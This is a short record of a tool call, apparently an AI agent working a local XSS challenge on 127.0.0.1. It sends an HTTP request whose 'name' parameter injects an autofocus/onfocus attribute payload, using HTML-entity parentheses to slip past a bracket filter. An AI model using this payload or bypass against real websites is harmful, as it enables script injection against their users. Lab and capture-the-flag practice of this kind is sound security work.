# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"利用 check.js 主动派发 focus 事件, 用 autofocus+onfocus 与 HTML 实体绕过括号过滤","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"identifier":"xss_autofocus_onfocus","query":{"name":"\" autofocus onfocus=alert\u0026#40;'XSS'\u0026#41; x=\""},"timeout":20,"url":"http://127.0.0.1:32957/page"},"identifier":"xss_autofocus_onfocus"}
```

